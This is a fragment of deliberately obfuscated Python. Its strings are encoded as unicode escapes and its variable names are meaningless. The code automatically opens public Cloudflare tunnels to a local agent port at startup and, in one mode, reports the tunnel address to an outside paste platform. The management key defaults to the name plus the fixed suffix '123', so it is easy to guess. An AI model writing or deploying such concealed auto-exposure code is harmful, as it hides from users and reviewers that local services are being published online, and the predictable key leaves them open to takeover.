    @classmethod
    def resolve_domain_file_path(cls):
        O0_var_1806 = Config.KPATH.strip()
        if not O0_var_1806:
            return os.path.join(cls._home_dir(), codecs.decode('\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u002e\\u0074\\u0078\\u0074', 'unicode_escape'))
        if O0_var_1806.startswith(codecs.decode('\\u0024\\u0048\\u004f\\u004d\\u0045', 'unicode_escape')):
            O0_var_1806 = os.path.join(cls._home_dir(), O0_var_1806[5:].lstrip(codecs.decode('\\u002f\\u005c', 'unicode_escape'))) if len(O0_var_1806) > 5 else cls._home_dir()
        elif O0_var_1806.startswith(codecs.decode('\\u007e', 'unicode_escape')):
            O0_var_1806 = os.path.expanduser(O0_var_1806)
        return O0_var_1806

    @classmethod
    def write_domain_file(cls, domain):
        cls._domain = domain
        O0_var_1807 = cls.resolve_domain_file_path()
        try:
            O0_var_1808 = os.path.dirname(os.path.abspath(O0_var_1807))
            if O0_var_1808:
                os.makedirs(O0_var_1808, exist_ok=True)
            with open(O0_var_1807, codecs.decode('\\u0077', 'unicode_escape'), encoding=codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')) as O0_var_1809:
                O0_var_1809.write(domain)
            Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\U0001f4c4\\u0020\\u96a7\\u9053\\u57df\\u540d\\u5df2\\u5199\\u5165\\u003a\\u0020', 'unicode_escape') + str(O0_var_1807))
        except OSError as exc:
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u57df\\u540d\\u6587\\u4ef6\\u5199\\u5165\\u5931\\u8d25\\u0020\\u0028', 'unicode_escape') + str(O0_var_1807) + codecs.decode('\\u0029\\u003a\\u0020', 'unicode_escape') + str(exc))

    @classmethod
    def delete_domain_file(cls):
        O0_var_1810 = cls.resolve_domain_file_path()
        try:
            if os.path.isfile(O0_var_1810):
                os.remove(O0_var_1810)
                Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\U0001f5d1\\ufe0f\\u0020\\u57df\\u540d\\u6587\\u4ef6\\u5df2\\u5220\\u9664\\u003a\\u0020', 'unicode_escape') + str(O0_var_1810))
        except OSError as exc:
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u57df\\u540d\\u6587\\u4ef6\\u5220\\u9664\\u5931\\u8d25\\u0020\\u0028', 'unicode_escape') + str(O0_var_1810) + codecs.decode('\\u0029\\u003a\\u0020', 'unicode_escape') + str(exc))

    @classmethod
    def on_baseinfo_success(cls):
        if not cls._baseinfo_hooked:
            cls._baseinfo_hooked = True
            cls.delete_domain_file()

    @classmethod
    def _stdin_loop(cls):
        while True:
            try:
                O0_var_1811 = sys.stdin.readline()
            except Exception:
                return
            if not O0_var_1811:
                return
            if O0_var_1811.strip() == codecs.decode('\\u002f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'):
                if cls._domain:
                    print(cls._domain, flush=True)
                else:
                    print(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e\\u0020\\u006e\\u006f\\u0074\\u0020\\u0072\\u0065\\u0061\\u0064\\u0079', 'unicode_escape'), flush=True)

    @classmethod
    def _tunnel_task(cls, manager, after_domain=None, silent=False, quic=False):
        try:
            O0_var_1812 = manager.create_tunnel(Config.PORT, silent=silent, quic=quic, source=codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065', 'unicode_escape'))
        except Exception as exc:
            if not silent:
                Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u542f\\u52a8\\u96a7\\u9053\\u521b\\u5efa\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(exc))
            return
        O0_var_1813 = O0_var_1812.get(codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape')) if isinstance(O0_var_1812, dict) else None
        if not O0_var_1813 and (not isinstance(O0_var_1812, dict)):
            O0_var_1814 = manager.list_tunnels()
            if not O0_var_1814:
                return
            O0_var_1813 = O0_var_1814[-1][codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape')]
        if not O0_var_1813:
            if not silent:
                Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\u23f3\\u0020\\u96a7\\u9053\\u57df\\u540d\\u5f85\\u5b9a\\u003a\\u0020\\u542f\\u52a8\\u6ce8\\u518c\\u672a\\u6210\\u529f\\u002c\\u0020\\u5b88\\u62a4\\u5faa\\u73af\\u5c06\\u6309\\u9000\\u907f\\u91cd\\u8bd5\\u002c\\u0020\\u6210\\u529f\\u540e\\u81ea\\u52a8\\u5199\\u5165\\u57df\\u540d\\u6587\\u4ef6', 'unicode_escape'))
            return
        if after_domain:
            after_domain(O0_var_1813)
        else:
            cls.write_domain_file(O0_var_1813)

    @classmethod
    def activate(cls, manager):
        if Config.KMODE == codecs.decode('\\u0032', 'unicode_escape') and cls.kname_valid():
            O0_var_1815 = Config.KMODE_QUIC
            Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\U0001f680\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0032\\u0025\\u0073\\u003a\\u0020\\u96a7\\u9053\\u57df\\u540d\\u5c06\\u4e0a\\u62a5\\u81f3\\u5916\\u90e8\\u5e73\\u53f0\\u0025\\u0073', 'unicode_escape') % (codecs.decode('\\u0071', 'unicode_escape') if O0_var_1815 else codecs.decode('', 'unicode_escape'), codecs.decode('\\u0020\\u0028\\u0051\\u0055\\u0049\\u0043\\u0020\\u4f20\\u8f93\\u0029', 'unicode_escape') if O0_var_1815 else codecs.decode('', 'unicode_escape')))
            manager.on_domain_change = lambda old_domain, new_domain: cls.report_domain_change(new_domain)
            threading.Thread(target=cls._tunnel_task, args=(manager,), kwargs={codecs.decode('\\u0061\\u0066\\u0074\\u0065\\u0072\\u005f\\u0064\\u006f\\u006d\\u0061\\u0069\\u006e', 'unicode_escape'): cls.report_shzal, codecs.decode('\\u0073\\u0069\\u006c\\u0065\\u006e\\u0074', 'unicode_escape'): True, codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'): O0_var_1815}, daemon=True, name=codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u002d\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')).start()
            return
        O0_var_1815 = Config.KMODE_QUIC
        Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u005d\\u0020\\U0001f680\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0031\\u0025\\u0073\\u003a\\u0020\\u542f\\u52a8\\u65f6\\u81ea\\u52a8\\u521b\\u5efa\\u4e34\\u65f6\\u96a7\\u9053\\u0025\\u0073', 'unicode_escape') % (codecs.decode('\\u0071', 'unicode_escape') if O0_var_1815 else codecs.decode('', 'unicode_escape'), codecs.decode('\\u0020\\u0028\\u0051\\u0055\\u0049\\u0043\\u0020\\u4f20\\u8f93\\u0029', 'unicode_escape') if O0_var_1815 else codecs.decode('', 'unicode_escape')))
        manager.on_domain_change = lambda old_domain, new_domain: cls.write_domain_file(new_domain)
        threading.Thread(target=cls._tunnel_task, args=(manager,), kwargs={codecs.decode('\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'): O0_var_1815}, daemon=True, name=codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u002d\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c', 'unicode_escape')).start()
        threading.Thread(target=cls._stdin_loop, daemon=True, name=codecs.decode('\\u006b\\u006d\\u006f\\u0064\\u0065\\u002d\\u0073\\u0074\\u0064\\u0069\\u006e', 'unicode_escape')).start()
_ARGO_BIND_KEY_SUFFIX = codecs.decode('\\u0031\\u0032\\u0033', 'unicode_escape')

def O0_fn_54(port):
    return str(Config.KNAME) + codecs.decode('\\u002d', 'unicode_escape') + str(port)

def O0_fn_55(name):
    return str(name) + str(_ARGO_BIND_KEY_SUFFIX)

def O0_fn_56(port, name=None, key=None):
    if name is None:
        O0_var_1816 = Config.KNAME or codecs.decode('', 'unicode_escape')
        if len(O0_var_1816) < 3:
            return codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u672a\\u8bbe\\u7f6e\\u6216\\u8fc7\\u77ed\\u0020\\u0028', 'unicode_escape') + str(len(O0_var_1816)) + codecs.decode('\\u003c\\u0033\\u0029\\u002c\\u0020\\u65e0\\u6cd5\\u6d3e\\u751f\\u4e0a\\u62a5\\u540d', 'unicode_escape')
        if not set(O0_var_1816) <= KModeController._SHZAL_NAME_CHARS:
            return codecs.decode('\\u004b\\u004e\\u0041\\u004d\\u0045\\u0020\\u542b\\u975e\\u6cd5\\u5b57\\u7b26\\u0020\\u0028\\u9650\\u5b57\\u6bcd\\u6570\\u5b57\\u53ca\\u0020\\u002b\\u005f\\u002d\\u005b\\u005d\\u002a\\u0024\\u003d\\u0040\\u002c\\u003b\\u002f\\u0029', 'unicode_escape')
        name = str(O0_var_1816) + codecs.decode('\\u002d', 'unicode_escape') + str(port)
    else:
        name = str(name)
    if key is None:
        key = O0_fn_55(name)
    else:
        key = str(key)
    if len(name) < 3:
        return codecs.decode('\\u4e0a\\u62a5\\u540d\\u8fc7\\u77ed\\u0020\\u0028', 'unicode_escape') + str(len(name)) + codecs.decode('\\u003c\\u0033\\u0029', 'unicode_escape')
    if not set(name) <= KModeController._SHZAL_NAME_CHARS:
        return codecs.decode('\\u4e0a\\u62a5\\u540d\\u542b\\u975e\\u6cd5\\u5b57\\u7b26\\u0020\\u0028\\u9650\\u5b57\\u6bcd\\u6570\\u5b57\\u53ca\\u0020\\u002b\\u005f\\u002d\\u005b\\u005d\\u002a\\u0024\\u003d\\u0040\\u002c\\u003b\\u002f\\u0029', 'unicode_escape')
    if len(key) < 8:
        return codecs.decode('\\u7ba1\\u7406\\u5bc6\\u94a5\\u8fc7\\u77ed\\u0020\\u0028', 'unicode_escape') + str(len(key)) + codecs.decode('\\u003c\\u0038\\u002c\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u5e73\\u53f0\\u5bc6\\u7801\\u7ea6\\u675f\\u0029', 'unicode_escape')
    return None

class ArgoTunnelInfo(BaseModel):
    tunnel_domain: str = Field(..., description=codecs.decode('\\u4e34\\u65f6\\u96a7\\u9053\\u516c\\u7f51\\u57df\\u540d', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u006c\\u0075\\u0063\\u006b\\u0079\\u002d\\u0077\\u0069\\u006c\\u0064\\u0066\\u006c\\u006f\\u0077\\u0065\\u0072\\u002d\\u0031\\u0061\\u0032\\u0062\\u0033\\u0063\\u0034\\u0064\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])
    port: int = Field(..., description=codecs.decode('\\u96a7\\u9053\\u8f6c\\u53d1\\u7684\\u672c\\u5730\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    created_at: str = Field(..., description=codecs.decode('\\u521b\\u5efa\\u65f6\\u95f4\\u0020\\u0028\\u0049\\u0053\\u004f\\u0038\\u0036\\u0030\\u0031\\u0020\\u0055\\u0054\\u0043\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0030\\u0038\\u002d\\u0031\\u0038\\u0054\\u0031\\u0030\\u003a\\u0030\\u0030\\u003a\\u0030\\u0030\\u005a', 'unicode_escape')])
    status: Optional[str] = Field(default=None, description=codecs.decode('\\u96a7\\u9053\\u72b6\\u6001\\u003a\\u0020\\u0061\\u006c\\u0069\\u0076\\u0065\\u007c\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067\\u007c\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), examples=[codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')])
    last_error: Optional[str] = Field(default=None, description=codecs.decode('\\u6700\\u8fd1\\u5931\\u8d25\\u539f\\u56e0\\u0020\\u0028\\u622a\\u65ad\\u0020\\u0033\\u0030\\u0030\\u0020\\u5b57\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0045\\u0043\\u004f\\u004e\\u004e\\u0052\\u0045\\u0046\\u0055\\u0053\\u0045\\u0044', 'unicode_escape')])
    last_error_at: Optional[str] = Field(default=None, description=codecs.decode('\\u6700\\u8fd1\\u5931\\u8d25\\u65f6\\u95f4\\u0020\\u0028\\u0049\\u0053\\u004f\\u0038\\u0036\\u0030\\u0031\\u0020\\u0055\\u0054\\u0043\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0031\\u0031\\u002d\\u0030\\u0039\\u0054\\u0031\\u0034\\u003a\\u0032\\u0030\\u003a\\u0030\\u0030\\u005a', 'unicode_escape')])
    consecutive_failures: Optional[int] = Field(default=None, description=codecs.decode('\\u8fde\\u7eed\\u5931\\u8d25\\u8f6e\\u6570', 'unicode_escape'), examples=[0])
    last_registered_at: Optional[str] = Field(default=None, description=codecs.decode('\\u6700\\u8fd1\\u6210\\u529f\\u6ce8\\u518c\\u65f6\\u95f4\\u0020\\u0028\\u0049\\u0053\\u004f\\u0038\\u0036\\u0030\\u0031\\u0020\\u0055\\u0054\\u0043\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0031\\u0031\\u002d\\u0030\\u0039\\u0054\\u0031\\u0034\\u003a\\u0031\\u0030\\u003a\\u0033\\u0036\\u005a', 'unicode_escape')])
    shz_name: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u7f3a\\u7701\\u6d3e\\u751f\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u002d\\u7aef\\u53e3\\u002c\\u0020\\u63a5\\u53e3\\u53ef\\u663e\\u5f0f\\u6307\\u5b9a\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])
    shz_url: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u5730\\u5740\\u0020\\u0028\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u53d1\\u5e03\\u9875\\u5b8c\\u6574\\u0020\\u0055\\u0052\\u004c\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])

class ArgoTunnelListResponse(SResponse):
    count: int = Field(..., description=codecs.decode('\\u96a7\\u9053\\u6570\\u91cf', 'unicode_escape'), examples=[1])
    tunnels: List[ArgoTunnelInfo] = Field(..., description=codecs.decode('\\u4e34\\u65f6\\u96a7\\u9053\\u5217\\u8868', 'unicode_escape'), examples=[[]])

class ArgoTunnelCreateRequest(BaseModel):
    port: Optional[int] = Field(default=None, ge=1, le=65535, description=codecs.decode('\\u96a7\\u9053\\u8f6c\\u53d1\\u7aef\\u53e3\\u002c\\u0020\\u7f3a\\u7701\\u4f7f\\u7528\\u0020\\u0061\\u0067\\u0065\\u006e\\u0074\\u0020\\u81ea\\u8eab\\u76d1\\u542c\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    duplicate: bool = Field(default=False, description=codecs.decode('\\u662f\\u5426\\u5141\\u8bb8\\u540c\\u4e00\\u7aef\\u53e3\\u91cd\\u590d\\u5efa\\u96a7\\u9053\\u0020\\u0028\\u9ed8\\u8ba4\\u0020\\u0066\\u0061\\u006c\\u0073\\u0065\\u0029', 'unicode_escape'), examples=[False])
    quic: bool = Field(default=False, description=codecs.decode('\\u8be5\\u96a7\\u9053\\u8fb9\\u7f18\\u4f20\\u8f93\\u662f\\u5426\\u8d70\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u0028\\u0055\\u0044\\u0050\\u002f\\u0037\\u0038\\u0034\\u0034\\u002c\\u0020\\u7f3a\\u7701\\u0020\\u0068\\u0032\\u0029\\u003b\\u0020\\u0051\\u0055\\u0049\\u0043\\u0020\\u8fde\\u7eed\\u5efa\\u8fde\\u5931\\u8d25\\u81ea\\u52a8\\u56de\\u9000\\u0020\\u0068\\u0032', 'unicode_escape'), examples=[False])
    shz: bool = Field(default=False, description=codecs.decode('\\u521b\\u5efa\\u540e\\u7ed1\\u5b9a\\u0020\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u0020\\u4e0a\\u62a5\\u0020\\u0028\\u4e0a\\u62a5\\u540d\\u7f3a\\u7701\\u6d3e\\u751f\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u002d\\u7aef\\u53e3\\u0029', 'unicode_escape'), examples=[False])
    shz_name: Optional[str] = Field(default=None, description=codecs.decode('\\u663e\\u5f0f\\u6307\\u5b9a\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u5b8c\\u6574\\u8986\\u76d6\\u6d3e\\u751f\\u503c\\u002c\\u0020\\u4e0d\\u518d\\u62fc\\u63a5\\u7aef\\u53e3\\u003b\\u0020\\u2265\\u0033\\u0020\\u5b57\\u7b26\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u0061\\u0070\\u0070', 'unicode_escape')])
    shz_key: Optional[str] = Field(default=None, description=codecs.decode('\\u663e\\u5f0f\\u6307\\u5b9a\\u7ba1\\u7406\\u5bc6\\u94a5\\u0020\\u0028\\u5b8c\\u6574\\u8986\\u76d6\\u6d3e\\u751f\\u503c\\u003b\\u0020\\u2265\\u0038\\u0020\\u5b57\\u7b26\\u002c\\u0020\\u4e0d\\u968f\\u67e5\\u8be2\\u63a5\\u53e3\\u4e0b\\u53d1\\u0029', 'unicode_escape'))

class ArgoTunnelCreateResponse(BaseModel):
    status: str = Field(..., description=codecs.decode('\\u0022\\u006f\\u006b\\u0022\\u0020\\u6216\\u0020\\u0022\\u0065\\u0072\\u0072\\u006f\\u0072\\u0022', 'unicode_escape'), examples=[codecs.decode('\\u006f\\u006b', 'unicode_escape')])
    created: bool = Field(..., description=codecs.decode('\\u96a7\\u9053\\u521b\\u5efa\\u7ed3\\u679c', 'unicode_escape'), examples=[True])
    tunnel_domain: Optional[str] = Field(default=None, description=codecs.decode('\\u4e34\\u65f6\\u96a7\\u9053\\u516c\\u7f51\\u57df\\u540d', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u006c\\u0075\\u0063\\u006b\\u0079\\u002d\\u0077\\u0069\\u006c\\u0064\\u0066\\u006c\\u006f\\u0077\\u0065\\u0072\\u002d\\u0031\\u0061\\u0032\\u0062\\u0033\\u0063\\u0034\\u0064\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])
    port: int = Field(..., description=codecs.decode('\\u672c\\u6b21\\u8bf7\\u6c42\\u7684\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    created_at: Optional[str] = Field(default=None, description=codecs.decode('\\u521b\\u5efa\\u65f6\\u95f4\\u0020\\u0028\\u0049\\u0053\\u004f\\u0038\\u0036\\u0030\\u0031\\u0020\\u0055\\u0054\\u0043\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0032\\u0030\\u0032\\u0036\\u002d\\u0030\\u0038\\u002d\\u0031\\u0038\\u0054\\u0031\\u0030\\u003a\\u0030\\u0030\\u003a\\u0030\\u0030\\u005a', 'unicode_escape')])
    transport: Optional[str] = Field(default=None, description=codecs.decode('\\u8fb9\\u7f18\\u4f20\\u8f93\\u003a\\u0020\\u0068\\u0032\\u007c\\u0071\\u0075\\u0069\\u0063', 'unicode_escape'))
    tunnel_status: Optional[str] = Field(default=None, description=codecs.decode('\\u96a7\\u9053\\u72b6\\u6001\\u003a\\u0020\\u0061\\u006c\\u0069\\u0076\\u0065\\u007c\\u0072\\u0065\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006e\\u0067\\u007c\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'), examples=[codecs.decode('\\u0061\\u006c\\u0069\\u0076\\u0065', 'unicode_escape')])
    last_error: Optional[str] = Field(default=None, description=codecs.decode('\\u6700\\u8fd1\\u5931\\u8d25\\u539f\\u56e0', 'unicode_escape'))
    last_error_at: Optional[str] = Field(default=None, description=codecs.decode('\\u6700\\u8fd1\\u5931\\u8d25\\u65f6\\u95f4', 'unicode_escape'))
    consecutive_failures: Optional[int] = Field(default=None, description=codecs.decode('\\u8fde\\u7eed\\u5931\\u8d25\\u8f6e\\u6570', 'unicode_escape'), examples=[0])
    shz_name: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u4ec5\\u7ed1\\u5b9a\\u540e\\u8fd4\\u56de\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])
    shz_url: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u5730\\u5740\\u0020\\u0028\\u4ec5\\u7ed1\\u5b9a\\u540e\\u8fd4\\u56de\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])
    message: Optional[str] = Field(default=None, description=codecs.decode('\\u5931\\u8d25\\u539f\\u56e0', 'unicode_escape'), examples=[codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0061\\u006c\\u0072\\u0065\\u0061\\u0064\\u0079\\u0020\\u0065\\u0078\\u0069\\u0073\\u0074\\u0073\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0038\\u0030\\u0030\\u0030\\u002c\\u0020\\u0073\\u0065\\u0074\\u0020\\u0064\\u0075\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0065\\u003d\\u0074\\u0072\\u0075\\u0065\\u0020\\u0074\\u006f\\u0020\\u0066\\u006f\\u0072\\u0063\\u0065\\u0020\\u0063\\u0072\\u0065\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape')])

class ArgoBindRequest(BaseModel):
    port: int = Field(..., ge=1, le=65535, description=codecs.decode('\\u76ee\\u6807\\u96a7\\u9053\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    tunnel_domain: Optional[str] = Field(default=None, description=codecs.decode('\\u540c\\u7aef\\u53e3\\u591a\\u96a7\\u9053\\u65f6\\u7528\\u4e8e\\u7cbe\\u786e\\u5b9a\\u4f4d', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u006c\\u0075\\u0063\\u006b\\u0079\\u002d\\u0077\\u0069\\u006c\\u0064\\u0066\\u006c\\u006f\\u0077\\u0065\\u0072\\u002d\\u0031\\u0061\\u0032\\u0062\\u0033\\u0063\\u0034\\u0064\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])
    shz_name: Optional[str] = Field(default=None, description=codecs.decode('\\u663e\\u5f0f\\u6307\\u5b9a\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u5b8c\\u6574\\u8986\\u76d6\\u6d3e\\u751f\\u503c\\u0020\\u004b\\u004e\\u0041\\u004d\\u0045\\u002d\\u7aef\\u53e3\\u003b\\u0020\\u2265\\u0033\\u0020\\u5b57\\u7b26\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u0061\\u0070\\u0070', 'unicode_escape')])
    shz_key: Optional[str] = Field(default=None, description=codecs.decode('\\u663e\\u5f0f\\u6307\\u5b9a\\u7ba1\\u7406\\u5bc6\\u94a5\\u0020\\u0028\\u5b8c\\u6574\\u8986\\u76d6\\u6d3e\\u751f\\u503c\\u0020\\u4e0a\\u62a5\\u540d\\u002b\\u0022\\u0031\\u0032\\u0033\\u0022\\u003b\\u0020\\u2265\\u0038\\u0020\\u5b57\\u7b26\\u002c\\u0020\\u4e0d\\u968f\\u67e5\\u8be2\\u63a5\\u53e3\\u4e0b\\u53d1\\u0029', 'unicode_escape'))

class ArgoBindResponse(BaseModel):
    status: str = Field(..., description=codecs.decode('\\u0022\\u006f\\u006b\\u0022\\u0020\\u6216\\u0020\\u0022\\u0065\\u0072\\u0072\\u006f\\u0072\\u0022', 'unicode_escape'), examples=[codecs.decode('\\u006f\\u006b', 'unicode_escape')])
    bound: bool = Field(..., description=codecs.decode('\\u7ed1\\u5b9a\\u7ed3\\u679c\\u0020\\u0028\\u0074\\u0072\\u0075\\u0065\\u003d\\u5df2\\u7ed1\\u5b9a\\u002c\\u0020\\u0066\\u0061\\u006c\\u0073\\u0065\\u003d\\u5df2\\u89e3\\u7ed1\\u6216\\u5931\\u8d25\\u0029', 'unicode_escape'), examples=[True])
    port: int = Field(..., description=codecs.decode('\\u672c\\u6b21\\u8bf7\\u6c42\\u7684\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    tunnel_domain: Optional[str] = Field(default=None, description=codecs.decode('\\u76ee\\u6807\\u96a7\\u9053\\u516c\\u7f51\\u57df\\u540d', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u006c\\u0075\\u0063\\u006b\\u0079\\u002d\\u0077\\u0069\\u006c\\u0064\\u0066\\u006c\\u006f\\u0077\\u0065\\u0072\\u002d\\u0031\\u0061\\u0032\\u0062\\u0033\\u0063\\u0034\\u0064\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])
    shz_name: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u540d\\u0020\\u0028\\u89e3\\u7ed1\\u540e\\u4e3a\\u7a7a\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])
    shz_url: Optional[str] = Field(default=None, description=codecs.decode('\\u7ed1\\u5b9a\\u4e0a\\u62a5\\u5730\\u5740\\u0020\\u0028\\u89e3\\u7ed1\\u540e\\u4e3a\\u7a7a\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0073\\u0068\\u007a\\u002e\\u0061\\u006c\\u002f\\u007e\\u006d\\u0079\\u006e\\u0061\\u006d\\u0065\\u002d\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])
    message: Optional[str] = Field(default=None, description=codecs.decode('\\u5931\\u8d25\\u539f\\u56e0', 'unicode_escape'), examples=[codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])

class ArgoTunnelDeleteRequest(BaseModel):
    port: int = Field(..., ge=1, le=65535, description=codecs.decode('\\u8981\\u5220\\u9664\\u7684\\u96a7\\u9053\\u8f6c\\u53d1\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
